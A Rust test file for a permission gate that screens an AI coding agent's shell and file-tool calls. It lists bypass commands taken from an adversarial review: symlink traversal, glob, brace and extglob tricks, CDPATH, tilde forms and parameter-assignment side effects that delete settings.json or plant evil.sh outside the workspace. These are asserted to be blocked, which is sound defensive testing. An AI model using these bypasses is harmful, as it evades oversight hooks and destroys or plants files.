    #[cfg(unix)] // Unix-only: builds Bash commands from native paths left unquoted, which Git Bash unescapes (`C:\x` -> `C:x`). Windows twins: claude_code_gate_windows_matrix.rs (#HorsieDev/214)
    #[tokio::test]
    async fn regular_session_blocks_symlink_cd_glob_expansion_and_traversal_bypasses() {
        let dir = make_temp_dir("ti-cc-gate-s180");
        let store = SessionStore::open(&dir).expect("open store");
        let space = store.list_user_spaces().unwrap()[0].clone();
        let space_b = store.create_space("Space B").expect("create space b");
        let bot = store
            .ensure_space_bot(&space.id, ThinkingLevel::Off)
            .expect("ensure bot");
        let bot_b = store
            .ensure_space_bot(&space_b.id, ThinkingLevel::Off)
            .expect("ensure bot b");
        let session = store
            .create_session_in_space(&space.id, Some("Dev".into()), "claude_code", "sonnet")
            .expect("create session");

        let ws = canonical_dir(&store.workspace_dir(&space.id));
        let ops = ws.join("ops");
        std::fs::create_dir_all(&ops).unwrap();
        let bot_bin = bot.bot_dir.join("bin");
        std::fs::create_dir_all(bot_bin.join("sub")).unwrap();
        let bot_b_bin = bot_b.bot_dir.join("bin");
        std::fs::create_dir_all(&bot_b_bin).unwrap();
        let data = canonical_dir(&dir);
        let settings = data.join("settings.json");
        std::fs::write(&settings, "{}").unwrap();

        // S-1 fixture: `<ws>/link -> <own bot>/bin/sub`, so `link/..` is `<own bot>/bin`.
        #[cfg(unix)]
        std::os::unix::fs::symlink(bot_bin.join("sub"), ws.join("link")).unwrap();

        let gate_dir = dir.join("gate-dir");
        let gate = ClaudeCodePreToolUseGate::new(
            store.clone(),
            ApprovalBroker::new(),
            broadcast::channel(16).0,
            session.id.clone(),
            gate_dir,
        );
        let cfg = make_config(&session.id, &ws, PermissionMode::FullAuto, true);

        let run = |tool: &'static str, input: Value, cwd: PathBuf| {
            let gate = &gate;
            let cfg = &cfg;
            async move {
                gate.evaluate(
                    &json!({ "tool_name": tool, "tool_input": input, "cwd": cwd.to_string_lossy() }),
                    cfg,
                    CancellationToken::new(),
                )
                .await
            }
        };

        let data_name = data.file_name().unwrap().to_string_lossy().into_owned();
        let data_parent = data.parent().unwrap().to_path_buf();
        let glob_data_name = format!("{}[{}]", &data_name[..data_name.len() - 1], &data_name[data_name.len() - 1..]);

        let mut blocked: Vec<(String, PathBuf)> = vec![
            // S-1: `symlink/..` must resolve through the symlink target before `..`.
            #[cfg(unix)]
            (format!("touch {}/link/../evil.sh", ws.display()), ws.clone()),
            #[cfg(unix)]
            ("echo x > link/../evil.sh".to_string(), ws.clone()),
            // S-2: a failed/skipped `cd` must not drop the previous cwd.
            (
                format!("cd {}; cd /nonexistent-s180; echo '{{}}' > settings.json", data.display()),
                ws.clone(),
            ),
            (
                format!("cd {}; cd /nonexistent-s180; touch evil.sh", bot_bin.display()),
                ws.clone(),
            ),
            (format!("true || cd {} && echo '{{}}' > settings.json", ws.display()), data.clone()),
            (format!("cd /nonexistent-s180 || cd {} && touch evil.sh", bot_bin.display()), ws.clone()),
            // S-3: `${VAR:=val}` side effects inside read-only builtins / arguments.
            (format!(": ${{T:={}}}; rm \"$T\"", settings.display()), ws.clone()),
            (format!("echo ${{T:={}}} >/dev/null; rm $T", settings.display()), ws.clone()),
            (format!("true ${{T={}}}; echo x > \"$T\"", settings.display()), ws.clone()),
            (format!("rm \"${{T:={}}}\"", settings.display()), ws.clone()),
            (format!(": ${{B:={}}}; touch $B/evil.sh", bot_bin.display()), ws.clone()),
            // S-4: glob / brace expansion must not bypass prefix checks.
            (format!("rm {}/setting[s].json", data.display()), ws.clone()),
            (format!("rm {}/*.json", data.display()), ws.clone()),
            (format!("rm {}/{{settings,x}}.json", data.display()), ws.clone()),
            (format!("rm {}/{}/settings.json", data_parent.display(), glob_data_name), ws.clone()),
            (format!("touch {}/bi?/evil.sh", bot.bot_dir.display()), ws.clone()),
            (format!("cat {}/*/bin/x", data.join("bots").display()), ws.clone()),
            (format!("ls {}/*/bin", data.join("bots").display()), ws.clone()),
            (format!("rm {}/*/../../settings.json", ws.display()), ws.clone()),
            // S-6: same-command relative symlink resolved against the link's directory.
            (
                "mkdir -p a && ln -s ../../../settings.json a/l && echo x > a/l".to_string(),
                ws.clone(),
            ),
            (
                format!("ln -s ../../{}/bin {}/l && touch {}/l/evil.sh", bot_b.id, ops.display(), ops.display()),
                ws.clone(),
            ),
            // S-7: recursive traversal of ancestor dirs of foreign bot `bin/`.
            (format!("rg foo {}", data.display()), ws.clone()),
            (format!("find {} -name x", data.display()), ws.clone()),
            (format!("grep -r foo {}", data.display()), ws.clone()),
            ("rg foo .".to_string(), data.clone()),
            (format!("ls -R {}", data.display()), ws.clone()),
        ];
        // S-1 via the Write tool too.
        let mut tool_blocked: Vec<(&'static str, Value, PathBuf)> = vec![
            ("Grep", json!({ "pattern": "x", "path": data.to_string_lossy() }), ws.clone()),
            ("Grep", json!({ "pattern": "x" }), data.clone()),
            ("Glob", json!({ "pattern": "**/*", "path": data.to_string_lossy() }), ws.clone()),
        ];
        #[cfg(unix)]
        tool_blocked.push((
            "Write",
            json!({ "file_path": ws.join("link/../evil.sh").to_string_lossy(), "content": "x" }),
            ws.clone(),
        ));

        for (cmd, cwd) in blocked.drain(..) {
            let res = run("Bash", json!({ "command": cmd }), cwd).await;
            assert!(res.is_err(), "S-180 regression: '{cmd}' MUST be blocked or require approval");
        }
        for (tool, input, cwd) in tool_blocked {
            let res = run(tool, input.clone(), cwd).await;
            assert!(res.is_err(), "S-180 regression: {tool} {input} MUST be blocked");
        }

        // Benign commands that MUST remain allowed.
        let allowed: Vec<(String, PathBuf)> = vec![
            (format!("cd {} && touch a.txt", ops.display()), ws.clone()),
            (format!("cd {}; touch b.txt", ops.display()), ws.clone()),
            (format!("cd {} && cd .. && touch c.txt", ops.display()), ws.clone()),
            ("ls *.rs".to_string(), ws.clone()),
            (format!("rm -f {}/*.tmp", ws.display()), ws.clone()),
            (format!("rm -f {}/{{a,b}}.tmp", ops.display()), ws.clone()),
            ("rg foo .".to_string(), ws.clone()),
            (format!("rg foo {}", ws.display()), ws.clone()),
            ("find . -name '*.rs'".to_string(), ws.clone()),
            ("ln -s ops opslink".to_string(), ws.clone()),
            (format!("ln -sf sub {}/sublink", ops.display()), ws.clone()),
            (": ${X:=foo}; echo \"$X\"".to_string(), ws.clone()),
            ("touch ${OUT:=out.txt}".to_string(), ws.clone()),
            ("echo '{}' > config.json".to_string(), ws.clone()),
        ];
        for (cmd, cwd) in allowed {
            let res = run("Bash", json!({ "command": cmd }), cwd).await;
            assert!(res.is_ok(), "benign command '{cmd}' must stay allowed: {res:?}");
        }
        for (tool, input) in [
            ("Grep", json!({ "pattern": "x" })),
            ("Grep", json!({ "pattern": "x", "path": ops.to_string_lossy() })),
            ("Glob", json!({ "pattern": "**/*.rs" })),
        ] {
            let res = run(tool, input.clone(), ws.clone()).await;
            assert!(res.is_ok(), "benign {tool} {input} must stay allowed: {res:?}");
        }

        let _ = std::fs::remove_dir_all(&dir);
    }

    /// Pure string parsing: runs on every OS.
    #[test]
    fn param_assignment_extraction() {
        let (a, unparsed) = extract_param_assignments(": ${T:=/x/y} ${U=$HOME/z} ${V:-n} '${W:=q}'");
        assert_eq!(
            a,
            vec![("T".to_string(), "/x/y".to_string()), ("U".to_string(), "$HOME/z".to_string())]
        );
        assert!(!unparsed);
        let (a, _) = extract_param_assignments("echo ${A:=${B:=/b}}");
        assert!(a.iter().any(|(n, _)| n == "A") && a.iter().any(|(n, v)| n == "B" && v == "/b"));
        assert!(extract_param_assignments("echo ${!r:=x}").1);
        assert!(has_param_assignment("${T:=x}"));
        assert!(!has_param_assignment("${T:-x} $T '${T:=x}'"));
    }

    #[cfg(unix)] // Unix-only: expects `/`-rooted results (`/t`); on Windows `resolve_path` maps them into Git Bash mounts (Git root, drives). Windows twins: claude_code_gate_windows_matrix.rs (#HorsieDev/214)
    #[test]
    fn symlink_target_resolution() {
        let mut out = Vec::new();
        let parsed = parse_shell_stage("ln -s ../../t /w/a/l");
        collect_symlink_target_candidates(
            &parsed,
            &[PathBuf::from("/cwd")],
            &HashMap::new(),
            "/home",
            "/data",
            &[],
            &mut out,
        );
        let norm = |out: &[String]| -> Vec<PathBuf> {
            out.iter().map(|p| resolve_path(Path::new("/"), p)).collect()
        };
        // Link created in `/w/a` (new name `l`): `../../t` -> `/t`.
        assert!(norm(&out).iter().any(|p| p == Path::new("/t")), "{out:?}");
        let mut out = Vec::new();
        let parsed = parse_shell_stage("ln -sf -t /w/d ../x");
        collect_symlink_target_candidates(&parsed, &[PathBuf::from("/cwd")], &HashMap::new(), "/home", "/data", &[], &mut out);
        assert!(norm(&out).iter().any(|p| p == Path::new("/w/x")), "{out:?}");
        // Hard links are not symlinks; targets resolve relative to cwd (handled elsewhere).
        let mut out = Vec::new();
        let parsed = parse_shell_stage("ln ../x /w/l");
        collect_symlink_target_candidates(&parsed, &[PathBuf::from("/cwd")], &HashMap::new(), "/home", "/data", &[], &mut out);
        assert!(out.is_empty());
    }

    /// Regression tests for the `#HorsieDev/180` adversarial review (B1-B7) and the two
    /// normal-session false positives (N1, N2).
    #[cfg(unix)]
    #[tokio::test]
    async fn regular_session_blocks_review_b1_to_b7_bypasses_without_false_positives() {
        let dir = make_temp_dir("ti-cc-gate-s180-b");
        let store = SessionStore::open(&dir).expect("open store");
        let space = store.list_user_spaces().unwrap()[0].clone();
        let space_b = store.create_space("Space B").expect("create space b");
        store
            .ensure_space_bot(&space.id, ThinkingLevel::Off)
            .expect("ensure bot");
        let bot_b = store
            .ensure_space_bot(&space_b.id, ThinkingLevel::Off)
            .expect("ensure bot b");
        let session = store
            .create_session_in_space(&space.id, Some("Dev".into()), "claude_code", "sonnet")
            .expect("create session");

        let ws = canonical_dir(&store.workspace_dir(&space.id));
        let ops = ws.join("ops");
        std::fs::create_dir_all(ops.join("sub")).unwrap();
        std::fs::create_dir_all(bot_b.bot_dir.join("bin")).unwrap();
        std::fs::write(bot_b.bot_dir.join("bin/x"), "#!/bin/sh\n").unwrap();
        let data = canonical_dir(&dir);
        std::fs::write(data.join("settings.json"), "{}").unwrap();
        let data_name = data.file_name().unwrap().to_string_lossy().into_owned();
        let data_parent = data.parent().unwrap().to_path_buf();
        let (name_head, name_last) = data_name.split_at(data_name.len() - 1);

        // B1 fixtures: workspace symlinks into the data dir whose LITERAL names contain glob
        // metacharacters (e.g. shipped by a cloned repo), plus a plain `zz` for unquoted globs.
        std::os::unix::fs::symlink(&data, ws.join("[x]")).unwrap();
        std::os::unix::fs::symlink(&data, ws.join("da*")).unwrap();
        std::os::unix::fs::symlink(&data, ws.join("zz")).unwrap();

        let gate_dir = dir.join("gate-dir");
        let gate = ClaudeCodePreToolUseGate::new(
            store.clone(),
            ApprovalBroker::new(),
            broadcast::channel(16).0,
            session.id.clone(),
            gate_dir,
        );
        let cfg = make_config(&session.id, &ws, PermissionMode::FullAuto, true);
        let run = |tool: &'static str, input: Value, cwd: PathBuf| {
            let gate = &gate;
            let cfg = &cfg;
            async move {
                gate.evaluate(
                    &json!({ "tool_name": tool, "tool_input": input, "cwd": cwd.to_string_lossy() }),
                    cfg,
                    CancellationToken::new(),
                )
                .await
            }
        };

        let bot_b_rel = format!("bots/{}", bot_b.id);
        let d = data.display().to_string();
        let w = ws.display().to_string();
        let p = data_parent.display().to_string();
        let root_home = horsie_core::policy::user_home_dir("root").expect("root has a home");
        let up_from_root_home = "../".repeat(root_home.components().count() - 1);

        let mut blocked_tools: Vec<(&'static str, Value)> = vec![
            // B1: literal tool paths through a `[x]` / `da*` symlink into the data dir.
            ("Write", json!({ "file_path": format!("{w}/[x]/settings.json"), "content": "{}" })),
            ("Edit", json!({ "file_path": format!("{w}/[x]/settings.json"), "old_string": "{", "new_string": "[" })),
            ("Write", json!({ "file_path": format!("{w}/da*/{bot_b_rel}/bin/evil.sh"), "content": "x" })),
            ("Read", json!({ "file_path": format!("{w}/[x]/{bot_b_rel}/bin/x") })),
            ("Grep", json!({ "pattern": "x", "path": format!("{w}/[x]") })),
            ("Glob", json!({ "pattern": "**/*", "path": format!("{w}/[x]") })),
        ];
        let blocked_bash: Vec<String> = vec![
            // B1: quoted literal names and unquoted globs that match a symlink into `<D>`.
            "echo x > '[x]/settings.json'".to_string(),
            "rm \"[x]/settings.json\"".to_string(),
            format!("cd '{w}/[x]' && echo x > settings.json"),
            format!("tee {w}/[x]/settings.json"),
            "rm z*/settings.json".to_string(),
            "cat z?/bots/*/bin/x".to_string(),
            // B2: unquoted `$VAR` flag/operand injection into read-only classifiers.
            format!("X='-o {d}/settings.json'; sort $X /dev/null"),
            format!("X='/dev/null {d}/settings.json'; uniq $X"),
            format!("X='-fprint {d}/settings.json'; find . $X"),
            format!("X='-o{d}/settings.json'; sort \"$X\" /dev/null"),
            // B3: same-command symlink to an ANCESTOR of the data dir.
            format!("ln -s {p} p && echo x > p/{data_name}/settings.json"),
            format!("ln -s / r && echo x > r{d}/settings.json"),
            // B4: array-subscript parameter assignment.
            format!(": ${{A[0]:={d}/settings.json}}; rm \"${{A[0]}}\""),
            format!(": ${{A[k]={d}/settings.json}}; rm $A"),
            // B5: `~-` (OLDPWD) and `~user` tilde forms.
            format!("cd {d} && cd {w} && rm ~-/settings.json"),
            format!("cd {d}; cd {w}; rm ~-/settings.json"),
            "rm ~-/settings.json".to_string(),
            format!("rm ~root/{up_from_root_home}{d}/settings.json"),
            format!("ls ~root/{up_from_root_home}{d}/bots/*/bin"),
            // B6: bash extglob and zsh alternation globs.
            format!("shopt -s extglob\nrm {p}/{name_head}@({name_last})/settings.json"),
            format!("rm {p}/{name_head}({name_last}|x)/settings.json"),
            format!("rm {p}/{name_head}+({name_last})/settings.json"),
            // B7: `CDPATH` makes `cd <name>` enter `<CDPATH entry>/<name>`.
            format!("export CDPATH={p}; cd {data_name}; echo x > settings.json"),
            format!("CDPATH={p} cd {data_name} && echo x > settings.json"),
            // Conditional / backgrounded `cd`s must not drop the cwd they may leave unchanged.
            format!("cd {d} || cd /tmp; echo x > settings.json"),
            format!("cd {d}; cd /nonexistent-s180 && cd /tmp; echo x > settings.json"),
            format!("cd {d} && false && cd /tmp; echo x > settings.json"),
            // Brace alternatives containing `/` must be expanded across the whole word.
            "tee {zz/settings.json,q}".to_string(),
            "rm {zz/settings.json,q}".to_string(),
            "tee {zz/,q}settings.json".to_string(),
            "tee z{z/settings.json,q}".to_string(),
            "rm -f {q,{x,zz/settings.json}}".to_string(),
            // Too many brace alternatives: fail closed.
            "touch {a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}".to_string(),
        ];
        for cmd in &blocked_bash {
            let res = run("Bash", json!({ "command": cmd }), ws.clone()).await;
            assert!(res.is_err(), "S-180 review regression: '{cmd}' MUST be gated");
        }
        // Backgrounded `cd` runs in a subshell: the next statement still runs in `<D>`.
        let res = run(
            "Bash",
            json!({ "command": format!("cd {w} & echo x > settings.json") }),
            data.clone(),
        )
        .await;
        assert!(res.is_err(), "backgrounded cd must not change the tracked cwd");
        for (tool, input) in blocked_tools.drain(..) {
            let res = run(tool, input.clone(), ws.clone()).await;
            assert!(res.is_err(), "S-180 review regression: {tool} {input} MUST be gated");
        }

        // N1 / N2 and other normal coding-session commands that MUST stay allowed.
        let allowed: Vec<String> = vec![
            "cd ops; touch x; cd ..; touch y".to_string(),
            "cd ops && cd - && touch x".to_string(),
            "cd ops && cd sub; cd ../..; touch z".to_string(),
            "cd ops || exit 1; touch w; cd ..; touch v".to_string(),
            "cd ops && cd .. && touch u".to_string(),
            "mkdir -p 'app/[id]' && touch 'app/[id]/page.tsx'".to_string(),
            "rm -f *.tmp".to_string(),
            "cd ops && ln -s ../app app2".to_string(),
            "X=out.txt; sort -o $X in.txt".to_string(),
            "cd ~+/ops && touch t".to_string(),
            "ls {src,tests}/lib.rs".to_string(),
            "touch ops/{a,sub/b}.txt".to_string(),
            "mkdir -p {src/x,tests}/{y,z}".to_string(),
        ];
        for cmd in &allowed {
            let res = run("Bash", json!({ "command": cmd }), ws.clone()).await;
            assert!(res.is_ok(), "benign command '{cmd}' must stay allowed: {res:?}");
        }
        for (tool, input) in [
            ("Write", json!({ "file_path": format!("{w}/app/[id]/page.tsx"), "content": "x" })),
            ("Edit", json!({ "file_path": format!("{w}/app/[id]/page.tsx"), "old_string": "a", "new_string": "b" })),
            ("Grep", json!({ "pattern": "x", "path": format!("{w}/app/[id]") })),
        ] {
            let res = run(tool, input.clone(), ws.clone()).await;
            assert!(res.is_ok(), "benign {tool} {input} must stay allowed: {res:?}");
        }

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn brace_expand_word_expands_whole_word() {
        let ex = |s: &str| brace_expand_word(s).unwrap();
        assert_eq!(ex("{zz/settings.json,q}"), ["zz/settings.json", "q"]);
        assert_eq!(ex("{zz/,q}settings.json"), ["zz/settings.json", "qsettings.json"]);
        assert_eq!(ex("z{z/settings.json,q}"), ["zz/settings.json", "zq"]);
        assert_eq!(ex("{src,tests}/lib.rs"), ["src/lib.rs", "tests/lib.rs"]);
        assert_eq!(ex("a{b,{c,d}e}f"), ["abf", "acef", "adef"]);
        assert_eq!(ex("{a{b,c}}"), ["{ab}", "{ac}"]);
        assert_eq!(ex("x{a,}"), ["xa", "x"]);
        // Not comma groups: left literal.
        assert_eq!(ex("{1..3}/x"), ["{1..3}/x"]);
        assert_eq!(ex("{a}"), ["{a}"]);
        assert_eq!(ex("${HOME}/x"), ["${HOME}/x"]);
        assert_eq!(ex("\\{a,b}"), ["\\{a,b}"]);
        assert_eq!(ex("{a,b"), ["{a,b"]);
        // Overflow fails closed.
        assert!(brace_expand_word(&"{a,b}".repeat(9)).is_none());
        assert_eq!(brace_expand_word(&"{a,b}".repeat(8)).unwrap().len(), 256);
    }
}
